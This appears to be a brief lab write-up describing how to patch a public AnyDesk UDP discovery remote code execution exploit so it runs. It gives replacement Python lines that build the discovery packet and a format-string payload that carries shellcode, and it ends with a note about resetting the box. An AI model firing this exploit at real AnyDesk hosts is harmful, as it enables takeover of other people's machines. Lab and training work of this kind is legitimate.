For this lab we used [AnyDesk UDP Discovery Remote Code Execution](https://devel0pment.de/?p=1881), although this is an old version which needed to be modified in the following ways:

Replace lines 11-21 with:
- `  d  = bytes([0x3e, 0xd1, 0x1])`
- `  d += struct.pack('>I', ad_id)`
- `  d += struct.pack('>I', 0)`
- `  d += bytes([0x2, os])`
- `  d += struct.pack('>I', len(hn)) + hn.encode('latin1')`
- `  d += struct.pack('>I', len(user)) + user.encode('latin1')`
- `  d += struct.pack('>I', 0)`
- `  d += struct.pack('>I', len(inf)) + inf.encode('latin1')`
- `  d += bytes([0])`
- `  d += struct.pack('>I', len(func)) + func.encode('latin1')`
- `  d += bytes([0x2, 0xc3, 0x51])`

Add a line at 37:
- `shellcode_str = “”.join([chr(b) for b in shellcode])`

And replace line 39 with:
- `p = gen_discover_packet(4919, 1, '\x85\xfe%1$*1$x%18x%165$ln' + shellcode_str, '\x85\xfe%18472249x%93$ln', 'ad', 'main')`

## Additional notes:
Make sure you reset the box before and after running the buffer overflow